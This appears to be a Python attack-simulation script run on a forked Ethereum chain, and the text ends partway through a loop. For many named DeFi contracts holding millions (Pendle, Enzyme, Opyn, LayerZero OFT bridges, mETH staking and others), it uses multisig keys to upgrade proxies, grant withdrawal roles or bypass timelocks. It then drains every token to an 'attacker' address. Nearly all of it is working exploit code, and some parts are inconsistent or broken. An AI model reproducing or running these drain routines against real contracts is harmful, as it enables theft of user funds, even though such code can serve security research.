# multisigs whose contracts hold $5M to $19M
import sys; from run import *
from eth_abi import encode
N=json.load(open('../dpow/nest.json')); I.update({k:tuple(v) for k,v in N['I'].items()}); KD.update(N['K'])
ME='0x00000000000000000000000000000000000a77ac'; hb_=lambda h:bytes.fromhex(h[2:]); z=bytes(32)
def E(sg,*a):
    t=[];q='';d=0
    for ch in sg[sg.index('(')+1:-1]:
        if ch==',' and d==0: t.append(q); q=''; continue
        d+=(ch=='(')-(ch==')'); q+=ch
    if q: t.append(q)
    return '0x'+(keccak(text=sg)[:4]+encode(t,list(a))).hex()
def step(n,x): print('  ',n+':',x['ok'] or why(x),flush=True); return x
USDC='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48'; STETH='0xae7ab96520de3a18e5e111b5eaab095312d7fe84'; WE='0xcd5fe23c85820f7b72d0926fc9b05b43e359b7ee'; XX='0x'+'44'*20
f=Fork(BLK,8697)
# a gas price above zero: one guard met before let every call without a gas price pass
def tx_(frm,to,data,value=0,gas=15000000):
    f.rpc('anvil_setBalance',[frm,hex(10**20)]) if frm!=ME else None; h=f.rpc('eth_sendTransaction',[{'from':frm,'to':to,'data':data,'gas':hex(gas),'gasPrice':'0x3b9aca00'}])
    if isinstance(h,dict): return {'ok':False,'why':h}
    for _ in range(400):
        x=f.rpc('eth_getTransactionReceipt',[h])
        if x: break
        time.sleep(.5)
    x['ok']=x['status']=='0x1'
    if not x['ok']: x['why']=f.rpc('eth_call',[{'from':frm,'to':to,'data':data,'gasPrice':'0x3b9aca00'},'latest'])
    return x
f.tx=tx_
import traceback
H=json.load(open('../downers/hold.json')); LOW=json.load(open('../dpow/low.json')); FM=lambda p:next(m for m in LOW if m.startswith('0x'+p)); PRI=json.load(open('../dten/val.json'))['price']
AY='0x'+'66'*20; AR='0x'+'77'*20; ADS='0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103'
def slot(a,s_): return f.rpc('eth_getStorageAt',[a,s_,'latest'])
def pa(a): return '0x'+slot(a,ADS)[-40:]
def toks(a): return [(s_,PRI[s_]['address'].lower()) for s_,_ in H[a] if s_ in PRI and s_!='ETH' and PRI[s_].get('address')]
def bal(t,a): return int(f.sc(t,'balanceOf(address)',(a,)),16) if t else int(f.rpc('eth_getBalance',[a,'latest']),16)
def before(a): return {**{s_:bal(t,a) for s_,t in toks(a)},'ETH':bal(None,a)}
def after(a,b):
    x=before(a); print('    ',a[:10],'before',{k:round(v/(1e18 if k=='ETH' else 10**PRI[k]['decimals']),3) for k,v in b.items() if v},'left',{k:v for k,v in x.items() if v>1},'| got',{k:round((bal(PRI[k]['address'].lower(),ME) if k!='ETH' else bal(None,ME)-10**19)/(1e18 if k=='ETH' else 10**PRI[k]['decimals']),3) for k,v in b.items() if v},flush=True)
def drain(a,b): step('the new code pays out',f.tx(ME,a,E('go(address[],address)',[t for _,t in toks(a)],ME))); after(a,b)
def direct(S,to,d,n='order'):
    step(n+', one key short',r.ms(S,to,d,short=True)); return step(n+', all keys',r.ms(S,to,d))
def upgrade(S,a,via=None):
    p=pa(a); b=before(a); print('  proxy admin',p,'owner','0x'+f.sc(p,'owner()')[-40:]); direct(S,p,upg(f,p,a),'new code'); drain(a,b)
def uups(S,a):
    b=before(a); d=E('upgradeToAndCall(address,bytes)',DI,b''); x=r.ms(S,a,d); 
    if not x['ok']: d=E('upgradeTo(address)',DI)
    step('new code, one key short',r.ms(S,a,d,short=True)); 
    if not x['ok']: x=r.ms(S,a,d)
    step('new code, all keys',x); drain(a,b)
def pendle(S):
    for a in LOW[S]:
        if int(pa(a),16): upgrade(S,a)
def morph(S):
    M='0xdc71366effa760804dcfc3edf87fa2a6f1623304'; T='0x542675e90e269f20ecbb9e0095d4751ac155b530'; P=pa(M); step('make itself a proposer, one key short',r.ms(S,T,E('grantRole(bytes32,address)',keccak(text='PROPOSER_ROLE'),S),short=True)); step('make itself a proposer',r.ms(S,T,E('grantRole(bytes32,address)',keccak(text='PROPOSER_ROLE'),S)))
    for a in LOW[S]:
        b=before(a); q=(P,0,hb_(upg(f,P,a)),z,z); step('order in the timelock',r.ms(S,T,E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*q,int(f.sc(T,'getMinDelay()'),16)))); step('run it at once',r.ms(S,T,E('execute(address,uint256,bytes,bytes32,bytes32)',*q))); drain(a,b)
def opyn(S):
    B2='0x65852e9cf13d1a3f330be2b95b2c1b4396d562e7'; a='0x684404f2aebad87a6803f13741b1d638bfe2c671'; b=before(a); direct(S,B2,E('updateImpl(bytes32,address)',keccak(text='MARGIN_POOL'),DI),'new code'); drain(a,b)
def buidl(S):
    a='0x9f205e1ac7698f59edbaa0a28c4a4c4ed605b722'; b=before(a); W=None
    for R_ in (keccak(text='WITHDRAWER_ROLE'),): direct(S,a,E('grantRole(bytes32,address)',R_,ME),'a new withdrawer')
    step('it withdraws',f.tx(ME,a,E('withdrawToken(address,uint256)',USDC,b['USDC']))); after(a,b)
def otb(S):
    a=list(LOW[S])[0]; c=int(f.sc(a,'remoteChainId()'),16); ep='0x'+f.sc(a,'lzEndpoint()')[-40:]; b=before(a); path=bytes.fromhex(ME[2:])+bytes.fromhex(a[2:]); direct(S,a,E('setTrustedRemoteAddress(uint16,bytes)',c,bytes.fromhex(ME[2:])),'a new trusted sender'); f.rpc('anvil_impersonateAccount',[ep]); f.rpc('anvil_setBalance',[ep,hex(10**20)]); n=1
    for s_,t in toks(a):
        q=bal(t,a); tv=int(f.sc(a,'totalValueLockedSD(address)',(t,)),16); rate=int(f.sc(a,'LDtoSDConversionRate(address)',(t,)),16); sd=min(tv,q//rate); pl=encode(['uint8','address','address','uint256','uint256','bool'],[1,t,ME,sd,sd,False]); n+=1; step('its message releases '+s_,f.tx(ep,a,E('lzReceive(uint16,bytes,uint64,bytes)',c,path,n,pl)))
    after(a,b)
def setcode(S):
    a=list(LOW[S])[0]; b=before(a); d=E('setCode(bytes)',hb_(json.load(open('fx/out/D.sol/D.json'))['deployedBytecode']['object'])); direct(S,a,d,'new code'); drain(a,b)
def zklink(S):
    a=list(LOW[S])[0]; K_='0xfbd68679271fda6ca9bf6f20993cd39e20072753'; b=before(a); n=0
    n=2; print('  managed contracts',n); direct(S,K_,E('startUpgrade(address[])',[Z,DI]),'start'); print('  after start: status',int(f.sc(K_,'upgradeStatus()'),16),'next',[f.sc(K_,'nextTargets(uint256)',(i,)) for i in range(2)],'managed',[f.sc(K_,'managedContracts(uint256)',(i,)) for i in range(2)],'version',f.sc(K_,'versionId()')); step('finish at once',r.ms(S,K_,E('finishUpgrade()'))); print('  after: status',int(f.sc(K_,'upgradeStatus()'),16),'version',f.sc(K_,'versionId()')); print('  impl',slot(a,'0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc'),'args',S,toks(a)[:7]); [print('   try',k,str(f.rpc('eth_call',[{'from':ME,'to':a,'data':E('go(address[],address)',v,ME)},'latest']))[:160]) for k,v in [('none',[])]+[(s_,[t]) for s_,t in toks(a)]]; drain(a,b)
def across(S):
    a=list(LOW[S])[0]; b=before(a); direct(S,a,E('setCrossChainContracts(uint256,address,address)',10,AY,ME),'an adapter of its own'); step('run the adapter',r.ms(S,a,E('relaySpokePoolAdminFunction(uint256,bytes)',10,encode(['address[]'],[[t for _,t in toks(a)]])))); after(a,b)
def enzyme(S):
    AZ='0x'+'88'*20; f.rpc('anvil_setCode',[AZ,O('Z','Z')]); FD='0x4f1c53f096533c04d8157efb6bca3eb22ddc6360'; D=int(f.sc(FD,'getReconfigurationTimelock()'),16); print('  wait for new settings',D)
    for a in LOW[S]:
        c='0x'+f.sc(a,'getAccessor()')[-40:]; IMG='0x'+f.sc(c,'getIntegrationManager()')[-40:]; b=before(a); ls=[t for _,t in toks(a) if bal(t,a)>0]; ar=encode(['address','bytes4','bytes'],[AZ,b'\x12\x34\x56\x78',encode(['address[]'],[ls])]); d=E('callOnExtension(address,uint256,bytes)',IMG,0,ar); step('a trade with its own adapter today',r.ms(S,c,d))
        q=E('createReconfigurationRequest(address,address,uint256,bytes,bytes)',a,'0x'+f.sc(c,'getDenominationAsset()')[-40:],0,b'',b''); direct(S,FD,q,'ask for settings without rules'); ex=E('executeReconfiguration(address)',a); step('switch at once',r.ms(S,FD,ex)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); step('switch after the wait',r.ms(S,FD,ex)); c='0x'+f.sc(a,'getAccessor()')[-40:]; step('the trade under the new settings',r.ms(S,c,d)); print('    ',a[:10],'before',{k:v for k,v in b.items() if v},'left',before(a),'adapter got',[bal(t,AZ) for t in ls],flush=True)
def oft(S):
    a=list(LOW[S])[0]; AM='0x43c42e363a5fc9ba71c5633ee455f232c718f084'; P2='0xa0a3df268ec7fa8315f932fe6314f27fe136af21'; M3='0xca11bde05977b3631167028862be2a173976ca11'; b=before(a); p=pa(a); direct(S,P2,upg(f,P2,AM,M3),'new code for the access manager'); cs=[(p,False,hb_(upg(f,p,a)))]; step('it gives the bridge new code',f.tx(ME,AM,'0x'+(keccak(text='aggregate3((address,bool,bytes)[])')[:4]+encode(['(address,bool,bytes)[]'],[cs])).hex())); drain(a,b)
import hashlib
sh=lambda b:hashlib.sha256(b).digest()
def droot(pk,wc,amt,sig):
    p=sh(pk+bytes(16)); s1=sh(sig[:64]); s2=sh(sig[64:]+bytes(32)); s_=sh(s1+s2); return sh(sh(p+wc)+sh((amt//10**9).to_bytes(8,'little')+bytes(24)+s_))
STK='0xe3cbd06d7dadb3f4e6557bab7edd924cd1489e8f'; URM='0x38fdf7b489316e03ed8754ad339cb5c4483fdcf9'
def tlrun(S,T,cs):
    D=int(f.sc(T,'getMinDelay()'),16); ar=([c[0] for c in cs],[0]*len(cs),[hb_(c[1]) for c in cs],z,z); sc=E('scheduleBatch(address[],uint256[],bytes[],bytes32,bytes32,uint256)',*ar,D); ex=E('executeBatch(address[],uint256[],bytes[],bytes32,bytes32)',*ar); print('  wait',D); direct(S,T,sc); step('run at once',r.ms(S,T,ex)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); step('run after the wait',r.ms(S,T,ex))
def methup(S):
    T=pa(STK); bs=[before(a) for a in(STK,URM)]; tlrun(S,T,[(a,E('upgradeToAndCall(address,bytes)',DI,b'')) for a in(STK,URM)]); [drain(a,b) for a,b in zip((STK,URM),bs)]
def methrole(S):
    T='0xd3f5f1c86ed68bac6ebc9be19eac6aa60c0186d2'; R_=[keccak(text=x) for x in('STAKING_MANAGER_ROLE','ALLOCATER_SERVICE_ROLE','INITIATOR_SERVICE_ROLE')]; b=bal(None,STK); tlrun(S,T,[(STK,E('grantRole(bytes32,address)',x,ME)) for x in R_]); f.rpc('anvil_setBalance',[ME,hex(10**20)])
    step('the new manager names his own withdrawal account',f.tx(ME,STK,E('setWithdrawalWallet(address)',ME))); un=int(f.sc(STK,'unallocatedETH()'),16); al=int(f.sc(STK,'allocatedETHForDeposits()'),16); mn=int(f.sc(STK,'minimumDepositAmount()'),16); mx=int(f.sc(STK,'maximumDepositAmount()'),16); print('  staking holds',b/1e18,'unallocated',un/1e18,'for deposits',al/1e18,'deposit size',mn/1e18,mx/1e18)
    step('he allocates it to deposits',f.tx(ME,STK,E('allocateETH(uint256,uint256,uint256)',0,un,0))); tot=un+al; amt=min(mx,max(mn,32*10**18)); n=tot//amt; wc=b'\x01'+bytes(11)+bytes.fromhex(ME[2:]); vs=[]
    for k in range(n): pk=sh(b'k%d'%k)+sh(b'l%d'%k)[:16]; sg=bytes(96); vs.append((0,amt,pk,wc,sg,droot(pk,wc,amt,sg)))
    DC_='0x00000000219ab540356cbb839cbe05303d7705fa'; done=0; b0=bal(None,DC_)
    for q in range(0,n,20):
        rt=hb_(f.sc(DC_,'get_deposit_root()')); sg_='initiateValidatorsWithDeposits((uint256,uint256,bytes,bytes,bytes,bytes32)[],bytes32)'; x=f.tx(ME,STK,'0x'+(keccak(text=sg_)[:4]+encode(['(uint256,uint256,bytes,bytes,bytes,bytes32)[]','bytes32'],[vs[q:q+20],rt])).hex(),gas=29000000)
        if not x['ok']: print('  stopped',why(x)); break
        done+=len(vs[q:q+20])
    print('  validators made with his withdrawal account',done,'of',n,'| deposit contract got',(bal(None,DC_)-b0)/1e18,'| staking left',bal(None,STK)/1e18,flush=True)
def okc(frm,to,d):
    x=f.rpc('eth_call',[{'from':frm,'to':to,'data':d,'gas':hex(15000000)},'latest']); return not isinstance(x,dict)
def via(S,actors):
    # which upgrade call works for which actor
    pass
def way(a,who):
    p=pa(a)
    if int(p,16):
        d=upg(f,p,a)
        if okc(who,p,d): return p,d,'proxy admin'
        if okc(who,a,E('upgradeTo(address)',DI)) and p==who: return a,E('upgradeTo(address)',DI),'admin itself'
    for d in(E('upgradeToAndCall(address,bytes)',DI,b''),E('upgradeTo(address)',DI)):
        if okc(who,a,d) and not okc('0x'+'99'*20,a,d): return a,d,'its own upgrade function'
def auto(S):
    for a,h in LOW[S].items():
        b=before(a); w=way(a,S); done=False
        if w:
            print('  ',a[:10],'way: Safe >',w[2]); step('new code, one key short',r.ms(S,w[0],w[1],short=True)); step('new code',r.ms(S,w[0],w[1])); drain(a,b); continue
        for T in h:
            md=f.sc(T,'getMinDelay()'); w=way(a,T)
            if not w or md=='0x' or isinstance(md,dict): continue
            D=int(md,16); q=(w[0],0,hb_(w[1]),z,z); sc=E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*q,D); ex=E('execute(address,uint256,bytes,bytes32,bytes32)',*q); print('  ',a[:10],'way: Safe > timelock',T,D,'>',w[2]); step('order, one key short',r.ms(S,T,sc,short=True)); x=step('order',r.ms(S,T,sc)); y=step('run at once',r.ms(S,T,ex)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); 
            if not y['ok']:
                y=step('run after the wait',r.ms(S,T,ex))
                if not y['ok']: y=step('run by a stranger',f.tx('0x'+'22'*20,T,ex))
            drain(a,b); done=True; break
        if not done: print('  ',a[:10],'NO UPGRADE WAY',h)

ST='0x'+'22'*20; CM='0x'+'33'*19+'02'
def one(S): return list(LOW[S])[0]
def deal(t,src,q): f.rpc('anvil_impersonateAccount',[src]); f.rpc('anvil_setBalance',[src,hex(10**20)]); step('  (test money)',f.tx(src,t,E('transfer(address,uint256)',ME,q)))
def wait(D): f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[])
def tlc(S,T,cs,who=None):
    # order in an OpenZeppelin timelock, wait, run
    D=int(f.sc(T,'getMinDelay()'),16); print('  timelock',T,'wait',D)
    for i,(to,d) in enumerate(cs):
        q=(to,0,hb_(d),z,bytes(31)+bytes([i])); direct(S,T,E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*q,D),'order %d'%i)
    ex=[E('execute(address,uint256,bytes,bytes32,bytes32)',to,0,hb_(d),z,bytes(31)+bytes([i])) for i,(to,d) in enumerate(cs)]
    step('run at once',r.ms(S,T,ex[0])); wait(D)
    for i,e in enumerate(ex):
        x=r.ms(S,T,e); step('run %d after the wait'%i,x if x['ok'] else f.tx(ST,T,e))
def ctl(S,T,cs):
    # order in a Compound timelock, wait, run
    D=int(f.sc(T,'delay()'),16); print('  timelock',T,'wait',D); eta=int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16)+D+3600; ag='(address,uint256,string,bytes,uint256)'
    for i,(to,d) in enumerate(cs): direct(S,T,E('queueTransaction'+ag,to,0,'',hb_(d),eta),'order %d'%i)
    step('run at once',r.ms(S,T,E('executeTransaction'+ag,cs[0][0],0,'',hb_(cs[0][1]),eta))); wait(D+3700)
    for i,(to,d) in enumerate(cs): step('run %d after the wait'%i,r.ms(S,T,E('executeTransaction'+ag,to,0,'',hb_(d),eta)))
def dollar(S): a=one(S); b=before(a); tlc(S,'0x9240f61f843276cf9d269edb2c846dde96184712',[(a,E('upgradeToAndCall(address,bytes)',DI,b''))]); drain(a,b)
OR='0x'+'33'*19+'0a'
def oracle(v): f.rpc('anvil_setCode',[OR,'0x7f'+v.to_bytes(32,'big').hex()+'60005260206000f3'])
OP='operate((address,uint256)[],(uint8,uint256,(bool,uint8,uint8,uint256),uint256,uint256,address,uint256,bytes)[])'
def act(k,m,q): return (k,0,(k==0,0,0,q),m,0,ME,0,b'')
def margin(a,coll,cq,outs):
    ct='0x'+f.sc(a,'getMarketTokenAddress(uint256)',(coll,))[-40:]; step('approve',f.tx(ME,ct,E('approve(address,uint256)',a,2**200)))
    acts=[act(0,coll,cq)]+[act(1,m,bal('0x'+f.sc(a,'getMarketTokenAddress(uint256)',(m,))[-40:],a)) for m in outs]; x='0x'+(keccak(text=OP)[:4]+encode(['(address,uint256)[]','(uint8,uint256,(bool,uint8,uint8,uint256),uint256,uint256,address,uint256,bytes)[]'],[[(ME,0)],acts])).hex()
    step('supply %d and borrow everything'%cq,f.tx(ME,a,x))
def solo(S):
    a=one(S); b=before(a); oracle(10**45); D=int(f.sc(S,'secondsTimeLocked()'),16); print('  wait of the wallet',D); cs=[E('ownerSetIsClosing(uint256,bool)',i,False) for i in(0,3)]+[E('ownerSetPriceOracle(uint256,address)',2,OR)]; ow=pick(S); ids=[]
    for d in cs:
        n=int(f.sc(S,'transactionCount()'),16); x=f.tx(ow[0],S,E('submitTransaction(address,uint256,bytes)',a,0,hb_(d))); ids.append(n)
        if d==cs[0]: wait(D+5); step('one key only, after the wait',f.tx(ow[0],S,E('executeTransaction(uint256)',n)))
        for o in ow[1:]: x=f.tx(o,S,E('confirmTransaction(uint256)',n))
        step('confirm',x)
        if d==cs[0]: step('run at once',f.tx(ow[0],S,E('executeTransaction(uint256)',n)))
    wait(D+5)
    for n in ids: step('run after the wait',f.tx(ow[0],S,E('executeTransaction(uint256)',n)))
    deal(USDC,'0x37305b1cd40574e4c5ce33f8e8306be057fd7341',10**6); margin(a,2,10**6,[0,3]); after(a,b)
def dolo(S):
    a=one(S); b=before(a); oracle(10**45); T='0xc2b66e247dae5ee749ae1d827190115f3653de06'; D=int(f.sc(T,'secondsTimeLocked()'),16); print('  wait',D); cs=[E('ownerSetIsClosing(uint256,bool)',i,False) for i in(0,4,6)]+[E('ownerSetPriceOracle(uint256,address)',5,OR)]; n=int(f.sc(T,'transactionCount()'),16) if isinstance(f.sc(T,'transactionCount()'),str) and len(f.sc(T,'transactionCount()'))>2 else 0; print('  transactions',n)
    for i,d in enumerate(cs): direct(S,T,E('submitTransaction(address,bytes)',a,hb_(d)),'order %d'%i)
    step('run at once',r.ms(S,T,E('executeTransaction(uint256)',n))); wait(D+5)
    for i in range(len(cs)): step('run %d'%i,r.ms(S,T,E('executeTransaction(uint256)',n+i)))
    UT='0xdac17f958d2ee523a2206206994597c13d831ec7'; deal(UT,'0x23878914efe38d27c4d67ab83ed1b93a74d4086a',10**6); margin(a,5,10**6,[0,2,4,6]); after(a,b)
def looks(S):
    a=one(S); b=before(a); T='0x5924a28caaf1cc016617874a2f0c3710d881f3c1'; LK='0xf4d2888d29d722226fafa5d9b24f9164c092421e'; W='0xc02aaa39b223fe8d0a0e5c4f27ead9083c756cc2'
    deal(LK,'0x465a790b428268196865a3ae2648481ad7e0d3b1',10**22); f.tx(ME,LK,E('approve(address,uint256)',a,2**200)); step('stake 10,000 LOOKS',f.tx(ME,a,E('deposit(uint256,bool)',10**22,False)))
    direct(S,T,E('transferOwnershipOfFeeSharingSystem(address)',ME),'new owner'); q=bal(W,a); sh=int(f.sc(a,'userInfo(address)',(ME,))[2:66],16); tot=int(f.sc(a,'totalShares()'),16); print('  share',sh/tot); step('the new owner sets the rewards',f.tx(ME,a,E('updateRewards(uint256,uint256)',q*tot//sh*999//1000,1))); wait(12); step('harvest',f.tx(ME,a,E('harvest()'))); after(a,b)
def ofts(S):
    for a in LOW[S]:
        b=before(a); x=oft(r,S,a,lambda to,d:direct(S,to,d,'new trusted sender'),30110,False); print('  releases',x); after(a,b); print('     attacker',[(s_,bal(t,ATT)) for s_,t in toks(a)])
import run as RUN; oft=RUN.oft
def native(S):
    v=one(S); T='0x9b9dc7c56e18cfda57d402ca7ded491b1544dc56'; b=before(v); ls=[(t,2**200) for _,t in toks(v) if bal(t,v)]; sg='setAllowance((address,uint256)[],address)'; d='0x'+(keccak(text=sg)[:4]+encode(['(address,uint256)[]','address'],[ls,ME])).hex(); direct(S,T,d,'allowance at once')
    ar=encode(['(address,uint256)[]','address'],[ls,ME])
    for k in range(6):
        sn=f.rpc('evm_snapshot',[]); x=r.ms(S,T,E('propose(uint8,bytes)',k,ar)); print('   proposal kind',k,x['ok'] or why(x)); f.rpc('evm_revert',[sn])
def treas(S): a=one(S); b=before(a); R_=f.sc(a,'WITHDRAW_AUTHORITY()'); print(R_); R_=[k for k in('WITHDRAW_AUTHOR','WITHDRAW_AUTHORITY','WITHDRAW_AUTHORIZER','WITHDRAW_AUTHOR_ROLE','WITHDRAW_AUTHORITY_ROLE') if len(str(f.sc(a,k+'()')))==66]; print(R_); R_=hb_(f.sc(a,R_[0]+'()')); direct(S,a,E('grantRole(bytes32,address)',R_,ME),'a new withdrawer'); step('it withdraws',f.tx(ME,a,E('withdrawEth(address,uint256)',ME,b['ETH']))); after(a,b)
def wd(sg):
    def g_(S):
        a=one(S); b=before(a)
        for s_,t in toks(a):
            q=bal(t,a)
            if q: direct(S,a,E(sg,*((ME,q,t) if sg.startswith('transferAsset') else (t,ME,q))),'withdraw '+s_)
        after(a,b)
    return g_
def oldtl(S):
    a=one(S); b=before(a); ctl(S,a,[(t,E('transfer(address,uint256)',ME,bal(t,a))) for _,t in toks(a) if bal(t,a)]); after(a,b)
def strong(S): a=one(S); b=before(a); ctl(S,'0xbe91e4074ffbbc208faa4d3a3b260ebbea162282',[('0x10a6354f5b1fdb96e7d36678557a55b639ea8aff',E('upgrade(address,address)',a,DI))]); drain(a,b)
def bor(S):
    a=one(S); b=before(a); RA='0x9778d78495cbbfce0b1f6194526a8c3d4b9c3aaf'; m=keccak(text='manage(address,bytes,uint256)')[:4]; tlc(S,'0x130ca661b9c0bcbcd1204adf9061a569d5e0ca24',[(RA,E('setPublicCapability(address,bytes4,bool)',a,m,True))])
    for s_,t in toks(a): step('anyone moves '+s_,f.tx(ME,a,E('manage(address,bytes,uint256)',t,hb_(E('transfer(address,uint256)',ME,bal(t,a))),0)))
    after(a,b)
def yo(S):
    m=keccak(text='manage(address,bytes,uint256)')[:4]
    for a in LOW[S]:
        b=before(a); direct(S,'0x9524e25079b1b04d904865704783a5aa0202d44d',E('setPublicCapability(address,bytes4,bool)',a,m,True),'open the vault to anyone')
        for s_,t in toks(a): step('anyone moves '+s_,f.tx(ME,a,E('manage(address,bytes,uint256)',t,hb_(E('transfer(address,uint256)',ME,bal(t,a))),0)))
        for s_,t in toks(a):
            q=bal(t,a)
            if q>10: step('or the owner itself, '+s_,r.ms(S,a,E('manage(address,bytes,uint256)',t,hb_(E('transfer(address,uint256)',ME,q)),0)))
        after(a,b)
def cerc(S): a=one(S); b=before(a); f.rpc('anvil_setCode',[CM,json.load(open('fx/out/D.sol/C.json'))['deployedBytecode']['object']]); ctl(S,'0x894cc200ddc79292c1bbc673706903f83ff9d787',[(a,E('_setComptroller(address)',CM))]); t=toks(a)[0][1]; step('borrow everything',f.tx(ME,a,E('borrow(uint256)',bal(t,a)))); after(a,b)
def rescue(S): a=one(S); b=before(a); tlc(S,'0x2225dabffc7f862c99477381e971e8b1fdab467e',[(a,E('updateRescuer(address)',ME))]); [step('rescue '+s_,f.tx(ME,a,E('rescueERC20(address,address,uint256)',t,ME,bal(t,a)))) for s_,t in toks(a) if bal(t,a)]; after(a,b)
def beacon(S):
    for a,h in LOW[S].items():
        b='0x'+slot(a,'0xa3f0ad74e5423aebfd80d3ef4346578335a9a72aeaee59ff6cb3582b35133d50')[-40:]; b0=before(a); print('  beacon',b); direct(S,b,E('upgradeTo(address)',DI),'new code for the beacon'); drain(a,b0)
def native2(S):
    v=one(S); T='0x9b9dc7c56e18cfda57d402ca7ded491b1544dc56'; b=before(v); ls=[(t,2**200) for _,t in toks(v) if bal(t,v)]; ar=encode(['(address,uint256)[]','address'],[ls,ME]); D=int(f.sc(T,'TIMELOCK_DELAY()'),16); print('  wait',D)
    for k in(0,2,3):
        sn=f.rpc('evm_snapshot',[]); step('propose kind %d, one key short'%k,r.ms(S,T,E('propose(uint8,bytes)',k,ar),short=True)); step('propose',r.ms(S,T,E('propose(uint8,bytes)',k,ar))); n=int(f.sc(T,'lastOperationId()'),16); step('run at once',r.ms(S,T,E('execute(uint256)',n))); wait(D+60); x=step('run after the wait',r.ms(S,T,E('execute(uint256)',n)))
        if x['ok'] and int(f.sc(ls[0][0],'allowance(address,address)',(v,ME)),16):
            for t,_ in ls: step('take '+t[:8],f.tx(ME,t,E('transferFrom(address,address,uint256)',v,ME,bal(t,v))))
            after(v,b); break
        f.rpc('evm_revert',[sn])
def bento(S):
    a=one(S); T='0x17e66b1e0260c930bfa567ff3ab5c71794279b94'; p=pa(a); b=before(a); sg='executeTransaction(address,uint256,string,bytes)'; direct(S,T,E(sg,p,0,'',hb_(upg(f,p,a))),'new code through its Timelock contract, at once'); drain(a,b)
def usdm(S):
    a=one(S); b=before(a); R_=keccak(text='COLLATERAL_MANAGER_ROLE'); T='0xbcfc599bcf30063b5d371a95af7b17c07b95c178'; tlc(S,T,[(a,E('grantRole(bytes32,address)',R_,ME)),(a,E('addCustodianAddress(address)',ME))])
    for s_,t in toks(a):
        if bal(t,a): step('move '+s_+' to the new custodian',f.tx(ME,a,E('transferToCustody(address,address,uint128)',ME,t,bal(t,a))))
    after(a,b)
def auct(S): a=one(S); b=before(a); tlc(S,'0x1dccd4628d48a50c1a7adea3848bcc869f08f8c2',[(a,E('withdraw(address,address,uint256)',t,ME,bal(t,a))) for _,t in toks(a) if bal(t,a)]); after(a,b)
def shares(S):
    a=one(S); b=before(a)
    for s_,t in toks(a):
        if bal(t,a): direct(S,a,E('withdrawAssetTo(address,address,uint256)',t,ME,bal(t,a)),'withdraw '+s_)
    after(a,b)
def oft8(S):
    for a in LOW[S]:
        t='0x'+f.sc(a,'token()')[-40:]; ep='0x'+f.sc(a,'endpoint()')[-40:]; b=before(a); sd=int(f.sc(a,'sharedDecimals()'),16); dc=int(f.sc(t,'decimals()'),16); q0=bal(t,a); sh=10**(dc-sd); direct(S,a,E('setPeer(uint32,bytes32)',30110,bytes(12)+hb_(ATT)),'new trusted sender'); left=q0//sh; n=1
        while left: q=min(left,2**64-1); left-=q; ms_=bytes(12)+hb_(ATT)+q.to_bytes(8,'big'); step('its message releases',f.tx(ep,a,E('lzReceive((uint32,bytes32,uint64),bytes32,bytes,address,bytes)',(30110,bytes(12)+hb_(ATT),n),keccak(ms_),ms_,ATT,b''))); n+=1
        after(a,b); print('     attacker got',bal(t,ATT)/10**dc)
def oftv1(S):
    a=one(S); t='0x'+f.sc(a,'token()')[-40:]; ep='0x'+f.sc(a,'lzEndpoint()')[-40:]; b=before(a); direct(S,a,E('setTrustedRemoteAddress(uint16,bytes)',110,hb_(ATT)),'new trusted sender'); path=hb_(ATT)+hb_(a); out=int(f.sc(a,'outboundAmount()'),16); q=min(bal(t,a),out); print('  outbound',out/1e6); pl=b'\0'+bytes(12)+hb_(ATT)+q.to_bytes(8,'big'); step('its message releases',f.tx(ep,a,E('lzReceive(uint16,bytes,uint64,bytes)',110,path,1,pl))); after(a,b); print('     attacker got',bal(t,ATT)/1e6)
def ctlup(S):
    a=one(S); b=before(a); p=pa(a); ctl(S,'0xba829003e6b5dd858fbed3945719939a6dc3073b',[(p,upg(f,p,a))]); drain(a,b)
def usdx(S):
    a=one(S); b=before(a); c='0xce2cf8b00fcb5946f495ebd15ff9f0001e024d46'; U='0xa1fa7777974312f7d801a8880714a218f76233f8'; SG='0x'+'99'*20; FT='0x'+'98'*20; kw=lambda v:'0x7f'+v.to_bytes(32,'big').hex()+'60005260206000f3'
    f.rpc('anvil_setCode',[FT,kw(1)]); f.rpc('anvil_setCode',[SG,kw(0x1626ba7e<<224)]); acc=b'A'*32; UT='0xdac17f958d2ee523a2206206994597c13d831ec7'
    X=lambda sg,ts,v:'0x'+(keccak(text=sg)[:4]+encode(ts,v)).hex()
    ORD='(bytes32,bytes32,bytes32,address,uint8,address,address,uint256,uint256,address,uint256,uint256,bytes32)'
    for R_ in('MINT_OPERATOR_ROLE','REDEEM_OPERATOR_ROLE'): direct(S,a,E('grantRole(bytes32,address)',keccak(text=R_),ME),'grant '+R_)
    step('whitelist',r.ms(S,c,E('setWhitelist(address,bool)',SG,True))); step('whitelist the receiver',r.ms(S,c,E('setWhitelist(address,bool)',ME,True))); step('account',r.ms(S,c,E('setSignerAccount(address,bytes32)',SG,acc)))
    for k,(rt,ch,sd,ia,oa) in enumerate([(b'R'*32,b'C'*32,0,FT,U),(b'S'*32,b'D'*32,1,U,UT)]):
        st='(bytes32,uint8,address,address,uint8,bool,uint256,uint256)'; step('route',r.ms(S,c,X('setRoute(%s)'%st,[st],[(rt,sd,ia,oa,0,True,0,0)])))
        st='(bytes32,bytes32,address,address,address,bytes32,bool,bytes32)'; step('channel',r.ms(S,c,X('setChannel(%s)'%st,[st],[(ch,rt,SG,Z,SG,z,True,z)])))
    s0=int(f.sc(U,'totalSupply()'),16); f.rpc('anvil_impersonateAccount',[SG]); f.rpc('anvil_setBalance',[SG,hex(10**20)]); step('approve',f.tx(SG,U,E('approve(address,uint256)',a,2**200)))
    q=bal(UT,a); dl=2**40
    for n,o in enumerate([(acc,b'R'*32,b'C'*32,SG,0,FT,U,1,10**24,SG,dl,777001,z),(acc,b'S'*32,b'D'*32,SG,1,U,UT,10**18,q,ME,dl,777002,z)]):
